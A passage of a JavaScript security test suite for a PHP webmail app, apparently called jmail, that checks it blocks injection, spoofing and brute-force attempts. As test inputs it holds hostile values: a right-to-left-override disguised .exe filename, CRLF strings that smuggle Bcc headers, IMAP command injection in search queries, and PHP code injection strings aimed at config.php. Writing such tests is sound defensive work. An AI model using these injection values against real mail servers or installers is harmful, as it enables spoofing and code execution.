    const after = (await jarek.req('GET', `/api/accounts/${accA.id}/messages?folder=INBOX`)).data.messages.find(m => m.uid === before.uid);
    assert.ok(after, 'wiadomość nadal w odebranych');
    assert.equal(after.seen, before.seen, 'GET nie zmienia flag');
    assert.equal((await jarek.req('GET', '/api/me')).status, 200, 'nadal zalogowany');
  });

  test('ukryte rozszerzenie pliku (znak U+202E) i znaki sterujące są usuwane z nazw i tematów', async () => {
    const fn = 'faktura‮fdp.exe';
    const raw = [`From: "Bank‮" <${B.user}>`, `To: ${A.user}`, `Subject: =?UTF-8?B?${Buffer.from('Pilne‮ ' + RUN).toString('base64')}?=`, 'MIME-Version: 1.0',
      'Content-Type: multipart/mixed; boundary="QQ"', '', '--QQ', 'Content-Type: text/plain', '', 'x', '--QQ',
      `Content-Type: application/octet-stream; name*=UTF-8''${encodeURIComponent(fn)}`,
      `Content-Disposition: attachment; filename*=UTF-8''${encodeURIComponent(fn)}`, 'Content-Transfer-Encoding: base64', '', 'TVo=', '--QQ--', ''].join('\r\n');
    await inject(A.user, raw);
    const m = await waitFor(async () => (await jarek.req('GET', `/api/accounts/${accA.id}/messages?folder=INBOX`)).data.messages.find(x => x.subject.includes(RUN) && x.subject.startsWith('Pilne')));
    assert.ok(!m.subject.includes('‮')); assert.ok(!m.from[0].name.includes('‮'));
    const full = (await jarek.req('GET', `/api/accounts/${accA.id}/messages/${m.uid}?folder=INBOX`)).data;
    assert.equal(full.attachments[0].filename, 'fakturafdp.exe');
    const a = await jarek.req('GET', `/api/accounts/${accA.id}/messages/${m.uid}/attachments/${full.attachments[0].idx}?folder=INBOX`);
    assert.doesNotMatch(decodeURIComponent(a.headers.get('content-disposition')), /‮/);
    assert.equal(a.headers.get('content-type'), 'application/octet-stream');
  });

  test('CRLF w nazwie nadawcy i w wyszukiwarce nie wstrzykuje nagłówków ani komend IMAP', async () => {
    const r = await jarek.req('PUT', `/api/accounts/${accB.id}`, { json: { display_name: 'Bob\r\nBcc: ofiara@test.local\r\nX-Evil: 1' } });
    assert.equal(r.status, 200); assert.doesNotMatch(r.data.display_name, /[\r\n]/);
    const fd = new FormData(); fd.append('to', A.user); fd.append('subject', `CRLF nadawca ${RUN}`); fd.append('text', 'x');
    const sent = await jarek.req('POST', `/api/accounts/${accB.id}/send`, { form: fd });
    assert.equal(sent.status, 200);
    await sleep(1500);
    const rawMail = execFileSync('bash', ['-c', 'grep -rlF -- "$1" /var/vmail/test.local/alice/Maildir/ | head -1 | xargs cat', '_', sent.data.messageId]).toString();
    assert.ok(rawMail.length > 50);
    assert.doesNotMatch(rawMail, /^Bcc:/m); assert.doesNotMatch(rawMail, /^X-Evil:/m);
    for (const q of ['x\r\nA1 LOGOUT', 'x" OR ALL "', '\\', ')(', '\u0000']) {
      const s2 = await jarek.req('GET', `/api/accounts/${accA.id}/messages?folder=INBOX&q=${encodeURIComponent(q)}`);
      assert.ok(s2.status < 500, `${JSON.stringify(q)} -> ${s2.status}`);
      if (s2.status === 200 && q.trim().replace(/\0/g, '') !== '') assert.ok(s2.data.total < 50, `zapytanie ${JSON.stringify(q)} nie może zwrócić wszystkiego`);
    }
    assert.equal((await jarek.req('PUT', `/api/accounts/${accB.id}`, { json: { display_name: 'Bob' } })).status, 200);
  });


  // ---- zgadywanie: osobna instancja (S2), żeby blokada IP nie wpływała na resztę testów
  test('zgadywanie hasła drugiej skrzynki przez jmail jest ograniczone', async () => {
    const c = new Client(S2.base);
    assert.equal((await c.login(A.user, A.pass)).status, 200);
    let locked = false;
    for (let i = 0; i < 10 && !locked; i++) {
      const r = await c.req('POST', '/api/accounts', { json: { email: B.user, password: 'zgaduje-' + i } });
      if (r.status === 429) locked = true; else assert.equal(r.status, 400);
    }
    assert.ok(locked, 'brak limitu prób');
    assert.equal((await c.req('POST', '/api/accounts', { json: acc(B) })).status, 429, 'nawet poprawne hasło czeka na koniec blokady');
    assert.equal((await c.req('GET', '/api/me')).status, 200, 'sesja nie została zakończona');
  });
});

// =====================================================================================
describe('Instalator w przeglądarce (install.php): bezpieczeństwo i zapis konfiguracji', () => {
  const dir = 'jinst1', dest = `/var/www/html/${dir}`, base = `${WEB}/${dir}/`;
  const inst = (o = {}) => runInstaller(base, dest, { domains: 'test.local', ...o });
  const cfgText = () => fs.readFileSync(`${dest}/config.php`, 'utf8');
  const untouched = () => assert.equal(cfgText().includes("'mail_server' => '',"), true, 'config.php nietknięty');
  before(() => {
    execFileSync('bash', [DEPLOY, dir], { env: { ...process.env, NO_MAILCFG: '1' } });
  });

  test('przed instalacją strona główna prowadzi do instalatora; API odpowiada 409', async () => {
    const r = await fetch(base, { redirect: 'manual' });
    assert.equal(r.status, 302); assert.match(r.headers.get('location'), /install\.php$/);
    const a = await new Client(base).req('GET', '/api/me');
    assert.equal(a.status, 409); assert.equal(a.data.setup, true);
    assert.equal((await new Client(base).login(A.user, A.pass)).status, 409);
  });

  test('strona instalatora: nagłówki, brak skryptów, brak pól konta, nazwa pliku potwierdzającego', async () => {
    const r = await fetch(base + 'install.php');
    assert.equal(r.status, 200);
    assert.match(r.headers.get('content-security-policy'), /script-src 'none'/);
    assert.match(r.headers.get('x-frame-options'), /DENY/);
    assert.match(r.headers.get('cache-control'), /no-store/);
    const sc = r.headers.getSetCookie().join('\n');
    assert.match(sc, /__Host-jmail_inst=/); assert.match(sc, /HttpOnly/i); assert.match(sc, /Secure/i); assert.match(sc, /SameSite=Strict/i);
    const html = await r.text();
    assert.match(html, /jmail-[0-9a-f]{20}\.txt/);
    assert.ok(!/<script/i.test(html));
    assert.ok(!/type="password"|name="username"/i.test(html), 'instalator nie tworzy żadnego konta');
  });

  test('instalator: język z Accept-Language, ?lang=, polski bez nagłówka, angielski dla nieznanego', async () => {
    const get = async (qs, al) => (await fetch(base + 'install.php' + qs, { headers: al === undefined ? {} : { 'accept-language': al } })).text();
    assert.match(await get('', '*'), /<html lang="pl"[\s\S]*Instalacja jmail/);
    assert.match(await get('', 'de-DE,de;q=0.9'), /<html lang="de"[\s\S]*jmail-Installation[\s\S]*Schritt 1/);
    assert.match(await get('', 'fr-CH'), /<html lang="fr"[\s\S]*Installation de jmail/);
    assert.match(await get('', 'ja-JP'), /<html lang="en"[\s\S]*jmail setup[\s\S]*Step 1/);
    assert.match(await get('?lang=uk', 'de'), /<html lang="uk"[\s\S]*Встановлення jmail/, 'parametr ?lang= wygrywa z nagłówkiem');
    assert.match(await get('?lang=es'), /Paso 1/);
    assert.match(await get('?lang=<script>', 'pl'), /<html lang="pl"/, 'nieznany ?lang= jest ignorowany');
    const html = await get('?lang=en');
    assert.match(html, /action="install\.php\?lang=en"/); assert.match(html, /id="installLangs"/); assert.ok(!/<script/i.test(html));
    assert.ok(!/\u2014/.test(html), 'bez pauzy em');
    for (const l of ['pl', 'en', 'de', 'es', 'fr', 'uk']) assert.ok(html.includes(`install.php?lang=${l}`) || l === 'en', `link do ${l}`);
  });

  test('instalator: błędy po angielsku i niemiecku (token CSRF, brak pliku)', async () => {
    const g = await fetch(base + 'install.php?lang=en'); const cookie = g.headers.getSetCookie().map(c => c.split(';')[0]).join('; ');
    const post = (q, body) => fetch(base + 'install.php' + q, { method: 'POST', redirect: 'manual', headers: { cookie, 'content-type': 'application/x-www-form-urlencoded' }, body });
    const r1 = await post('?lang=en', 'csrf=zly&mail_server=x'); const t1 = await r1.text();
    assert.equal(r1.status, 403); assert.match(t1, /The setup session has expired/);
    const html = await (await fetch(base + 'install.php?lang=de', { headers: { cookie } })).text();
    const csrf = (html.match(/name="csrf" value="([^"]+)"/) || [])[1];
    assert.ok(csrf);
    const r2 = await post('?lang=de', 'csrf=' + csrf + '&mail_server=x'); const t2 = await r2.text();
    assert.equal(r2.status, 403); assert.match(t2, /Ich finde die Datei jmail-[0-9a-f]{20}\.txt im Installer-Verzeichnis nicht/);
    untouched();
  });

  test('bez pliku potwierdzającego (bez dostępu FTP) nie da się zainstalować', async () => {
    const r = await inst({ proof: false });
    assert.equal(r.status, 403); assert.match(r.text, /Nie widzę pliku/);
    untouched();
  });

  test('plik innej przeglądarki, błędny token CSRF i obcy Origin są odrzucane', async () => {
    // plik powstaje dla przeglądarki A, ale formularz wysyła przeglądarka B (atakujący)
    const a = await fetch(base + 'install.php'); const ha = await a.text();
    const codeA = ha.match(/jmail-([0-9a-f]{20})\.txt/)[1];
    fs.writeFileSync(`${dest}/jmail-${codeA}.txt`, '');
    const b = await inst({ proof: false });
    assert.equal(b.status, 403, 'plik dla innej przeglądarki nie wystarcza');
    // bez ciasteczka, z cudzym tokenem
    const csrfA = ha.match(/name="csrf" value="([0-9a-f]+)"/)[1];
    const c = await inst({ proof: false, cookie: '', csrf: csrfA });
    assert.equal(c.status, 403); assert.match(c.text, /wygasła/);
    // poprawna przeglądarka, ale żądanie z obcej strony
    const d = await inst({ headers: { origin: 'https://evil.example' } });
    assert.equal(d.status, 403); assert.match(d.text, /źródło/);
    untouched();
  });

  test('bez wykrytych i wpisanych domen instalacja się nie uda', async () => {
    const r = await inst({ domains: '' });
    assert.equal(r.status, 400); assert.match(r.text, /Nie wykryto domen/);
  });

  test('niepoprawny serwer poczty lub domena: błąd, config.php bez zmian', async () => {
    for (const host of ['1.2.3.4', 'localhost', "evil.com';phpinfo();//", 'a_b.test.local', '', 'http://mail.test.local']) {
      const r = await inst({ host });
      assert.equal(r.status, 400, host); assert.match(r.text, /poprawną nazwę serwera/, host);
    }
    const r = await inst({ domains: 'zla domena!, test.local' }); assert.equal(r.status, 400); assert.match(r.text, /Niepoprawna domena/);
    untouched();
  });

  test('Turnstile w instalatorze: oba klucze albo żaden; zły format odrzucony, config.php bez zmian', async () => {
    const send = (o) => runInstaller(base, dest, { domains: 'test.local', ...o });
    // runInstaller nie ma pól Turnstile, więc wysyłamy formularz ręcznie
    const post = async (site, secret) => {
      const g = await fetch(base + 'install.php'); const html = await g.text();
      const cookie = g.headers.getSetCookie().map(c => c.split(';')[0]).join('; ');
      fs.writeFileSync(`${dest}/jmail-${html.match(/jmail-([0-9a-f]{20})\.txt/)[1]}.txt`, '');
      const f = new URLSearchParams({ csrf: html.match(/name="csrf" value="([0-9a-f]+)"/)[1], mail_server: HOST, domains: 'test.local', turnstile_site_key: site, turnstile_secret: secret });
      const p = await fetch(base + 'install.php', { method: 'POST', redirect: 'manual', headers: { cookie, 'content-type': 'application/x-www-form-urlencoded' }, body: f });
      return { status: p.status, text: await p.text() };
    };
    for (const [a, b] of [['1x00000000000000000000AA', ''], ['', 'sekret-testowy-123456'], ['krótki', 'sekret-testowy-123456'], ["x';phpinfo();//aaaaaaaa", 'sekret-testowy-123456']]) {
      const r = await post(a, b);
      assert.equal(r.status, 400, `${a}/${b}`); assert.match(r.text, /Turnstile/);
    }
    untouched();
  });

  test('serwer, którego nie da się bezpiecznie połączyć (zły certyfikat, brak serwera), jest odrzucany', async () => {
    let r = await inst({ host: BAD_HOST });
    assert.equal(r.status, 400); assert.match(r.text, /Nie mogę bezpiecznie połączyć się/);
    r = await inst({ host: 'nie-ma-takiego.test.local' });
    assert.equal(r.status, 400); assert.match(r.text, /Nie mogę bezpiecznie połączyć się/);
    untouched();
  });

  test('udana instalacja: zapis serwera i domen do config.php, sprzątanie plików, instalator znika, logowanie skrzynką', async () => {
    fs.writeFileSync(`${dest}/jmail-aaaaaaaaaaaaaaaaaaaa.txt`, ''); // porzucony plik z wcześniejszej próby
    // formularz ręcznie, żeby podać też klucze Turnstile
    const g = await fetch(base + 'install.php'); const html = await g.text();
    const cookie = g.headers.getSetCookie().map(c => c.split(';')[0]).join('; ');
    fs.writeFileSync(`${dest}/jmail-${html.match(/jmail-([0-9a-f]{20})\.txt/)[1]}.txt`, '');
    const pr = await fetch(base + 'install.php', { method: 'POST', redirect: 'manual', headers: { cookie, 'content-type': 'application/x-www-form-urlencoded' },
      body: new URLSearchParams({ csrf: html.match(/name="csrf" value="([0-9a-f]+)"/)[1], mail_server: HOST, domains: 'Test.local, firma-test.pl',
        turnstile_site_key: '1x00000000000000000000AA', turnstile_secret: 'sekret-testowy-123456' }) });
    const r = { status: pr.status, text: await pr.text() };
    assert.equal(r.status, 200, r.text.slice(0, 400)); assert.match(r.text, /Gotowe/); assert.match(r.text, /Turnstile/);
    assert.match(cfgText(), /'turnstile_site_key' => '1x00000000000000000000AA',/);
    assert.match(cfgText(), /'turnstile_secret' => 'sekret-testowy-123456',/);
    assert.match(r.text, /install\.php został usunięty/);
    const cfg = cfgText();
    assert.match(cfg, new RegExp(`'mail_server' => '${HOST.replace(/\./g, '\\.')}',`));
    assert.match(cfg, /'allowed_domains' => \['firma-test\.pl', 'test\.local'\],/);
    assert.match(cfg, /'mail_imap' => 'tls:993'/, 'reszta konfiguracji nietknięta');
    assert.ok(!fs.existsSync(`${dest}/install.php`));
    assert.deepEqual(fs.readdirSync(dest).filter(f => /^jmail-.*\.txt$/.test(f)), [], 'pliki potwierdzające usunięte');
    assert.equal((await fetch(base + 'install.php')).status, 404);
    const c = new Client(base);
    assert.equal((await c.login(A.user, A.pass)).status, 400, 'włączony Turnstile wymaga tokenu');
    assert.deepEqual((await c.req('GET', '/api/public')).data, { turnstile: '1x00000000000000000000AA' });
    fs.writeFileSync(`${dest}/config.php`, cfgText().replace(/'turnstile_site_key' => '[^']*',/, "'turnstile_site_key' => '',"));
    await sleep(2500);
    assert.equal((await c.login(A.user, A.pass)).status, 200, 'logowanie adresem i hasłem skrzynki, bez zakładania konta');
    const me = await c.req('GET', '/api/me');
    assert.deepEqual(me.data.mailDomains, ['firma-test.pl', 'test.local'], 'nowa konfiguracja działa od razu');
    assert.equal((await c.req('POST', '/api/accounts', { json: acc(B) })).status, 200, 'druga skrzynka dodana na serwerze z instalatora');
  });

  test('nieudany zapis config.php (zmieniony plik) kończy się instrukcją ręczną', async () => {
    execFileSync('bash', [DEPLOY, 'jinst2'], { env: { ...process.env, NO_MAILCFG: '1' } });
    const d6 = '/var/www/html/jinst2';
    fs.writeFileSync(`${d6}/config.php`, fs.readFileSync(`${d6}/config.php`, 'utf8').replace(/^.*'mail_server'.*$/m, ''));
    execFileSync('chown', ['www-data:www-data', `${d6}/config.php`]);
    const r = await runInstaller(`${WEB}/jinst2/`, d6, { domains: 'test.local' });
    assert.equal(r.status, 400); assert.match(r.text, /Nie udało się zapisać config\.php/);
    assert.ok(fs.existsSync(`${d6}/install.php`), 'instalator zostaje, bo instalacja się nie udała');
    assert.equal((await new Client(`${WEB}/jinst2/`).login(A.user, A.pass)).status, 409);
  });
});

// =====================================================================================
describe('Cloudflare Turnstile przy logowaniu (atrapa serwera weryfikacji)', () => {
  let fake, T, calls = [];
  before(async () => {
    const http = await import('node:http');
    fake = http.createServer((req, res) => {
      let b = ''; req.on('data', d => b += d); req.on('end', () => {
        const p = new URLSearchParams(b); calls.push(Object.fromEntries(p));
        const tok = p.get('response');
        res.setHeader('content-type', 'application/json');
        if (p.get('secret') !== 'sekret-testowy-123456') return res.end(JSON.stringify({ success: false, 'error-codes': ['invalid-input-secret'] }));
        if (tok === 'tok-ok') return res.end(JSON.stringify({ success: true }));
        if (tok === 'tok-inna-domena') return res.end(JSON.stringify({ success: true, hostname: 'evil.example' }));
        if (tok === 'tok-smiec') return res.end('<html>nie json</html>');
        res.end(JSON.stringify({ success: false, 'error-codes': ['invalid-input-response'] }));
      });
    });
    await new Promise(r => fake.listen(8197, '127.0.0.1', r));
    T = await startServer('jtest6', `    'turnstile_site_key' => '1x00000000000000000000AA',\n    'turnstile_secret' => 'sekret-testowy-123456',\n    'turnstile_verify_url' => 'http://127.0.0.1:8197/siteverify',`, false);
  });
  after(() => fake && fake.close());
  const login = (cf, pw = A.pass) => new Client(T.base).req('POST', '/api/login', { json: { email: A.user, password: pw, cf } });

  test('strona i API podają tylko klucz publiczny; CSP zezwala na Cloudflare tylko gdy ochrona jest włączona', async () => {
    const pub = await new Client(T.base).req('GET', '/api/public');
    assert.equal(pub.status, 200); assert.deepEqual(pub.data, { turnstile: '1x00000000000000000000AA' });
    assert.doesNotMatch(JSON.stringify(pub.data), /sekret/);
    const csp = (await fetch(T.base)).headers.get('content-security-policy');
    assert.match(csp, /script-src 'self' https:\/\/challenges\.cloudflare\.com;/); assert.match(csp, /frame-src 'self' https:\/\/challenges\.cloudflare\.com/);
    const off = await new Client(S.base).req('GET', '/api/public');
    assert.deepEqual(off.data, { turnstile: null });
    assert.doesNotMatch((await fetch(S.base)).headers.get('content-security-policy'), /cloudflare/);
  });
  test('bez tokenu, ze złym tokenem i z tokenem z innej domeny logowanie jest odrzucane (zanim sprawdzi hasło)', async () => {
    calls = [];
    const a = await login(undefined); assert.equal(a.status, 400); assert.equal(a.data.needBot, true);
    const b = await login('zly-token'); assert.equal(b.status, 400); assert.equal(b.data.needBot, true);
    const c = await login('tok-inna-domena'); assert.equal(c.status, 400);
    const d = await login('x'.repeat(3000)); assert.equal(d.status, 400);
    assert.equal(calls.length, 2, 'zbyt długi token i brak tokenu nie wołają Cloudflare');
  });
  test('poprawny token: logowanie działa; secret i IP trafiają do weryfikacji, token nie jest ponownie przyjmowany od innej sesji bez weryfikacji', async () => {
    calls = [];
    const r = await login('tok-ok');
    assert.equal(r.status, 200, JSON.stringify(r.data));
    assert.equal(calls[0].secret, 'sekret-testowy-123456'); assert.equal(calls[0].response, 'tok-ok'); assert.ok(calls[0].remoteip);
  });
  test('boty bez tokenu nie zużywają limitu prób hasła (nie da się zablokować cudzej skrzynki bez rozwiązania wyzwania)', async () => {
    for (let i = 0; i < 12; i++) assert.equal((await login(undefined, 'zle-' + i)).status, 400);
    assert.equal((await login('tok-ok')).status, 200, 'poprawne logowanie nadal działa');
  });
  test('zły adres/hasło z poprawnym tokenem: zwykły błąd 401 (a nie komunikat o botach)', async () => {
    const r = await login('tok-ok', 'zle-haslo');
    assert.equal(r.status, 401); assert.match(r.data.error, /Błędny adres lub hasło/);
  });
  test('Cloudflare niedostępny lub odpowiedź nie-JSON: odmowa (fail closed), 502', async () => {
    const r = await login('tok-smiec');
    assert.equal(r.status, 502); assert.match(r.data.error, /Cloudflare/);
    fake.close(); await sleep(200);
    const r2 = await login('tok-ok'); assert.equal(r2.status, 502);
  });
});

// =====================================================================================
describe('Ochrona przed zgadywaniem haseł (na końcu, bo blokuje IP)', () => {
  test('po serii błędów skrzynka i IP są blokowane, także dla poprawnego hasła', async () => {
    let locked = false;
    for (let i = 0; i < 12 && !locked; i++) {
      const r = await new Client(S.base).login(A.user, 'zle-' + i);
      if (r.status === 429) locked = true;
    }
    assert.ok(locked, 'brak blokady');
    const ok = await new Client(S.base).login(A.user, A.pass);
    assert.equal(ok.status, 429);
  });
  test('istniejące sesje działają dalej mimo blokady (atak nie wylogowuje)', async () => {
    assert.equal((await jarek.req('GET', '/api/me')).status, 200);
  });
});

// =====================================================================================
describe('Serwer bez obsługi .htaccess (np. nginx)', () => {
  let srv, base;
  before(async () => {
    execFileSync('bash', [DEPLOY, 'jtest3'], { env: { ...process.env, NO_MAILCFG: '1', EXTRA_CFG: "    'require_https' => false," } });
    srv = spawn('php', ['-S', '127.0.0.1:8099', '-t', '/var/www/html/jtest3'], { stdio: 'ignore', env: { ...process.env, PHP_CLI_SERVER_WORKERS: '4' } });
    base = 'http://127.0.0.1:8099/';
    await sleep(800);
  });
  after(() => srv && srv.kill());
  test('instalator wykrywa publiczny katalog danych i odmawia instalacji', async () => {
    const r = await runInstaller(base, '/var/www/html/jtest3', { domains: 'test.local' });
    assert.match(r.html, /class="bad">✗ Katalog danych niedostępny z internetu/);
    assert.equal(r.status, 400); assert.match(r.text, /publicznie/);
    // nazwa bazy jest losowa - nawet bez .htaccess nie da się jej zgadnąć
    const name = path.basename(dbFile('/var/www/html/jtest3/data'));
    assert.match(name, /^jmail-[0-9a-f]{24}\.sqlite$/);
    // klucz i konfiguracja to pliki PHP - przy wywołaniu nic nie zdradzają
    for (const p of ['app/key.php', 'config.php', 'data/dbname.php']) {
      const t = await (await fetch(base + p)).text();
      assert.equal(t.trim(), '', p);
    }
  });
});
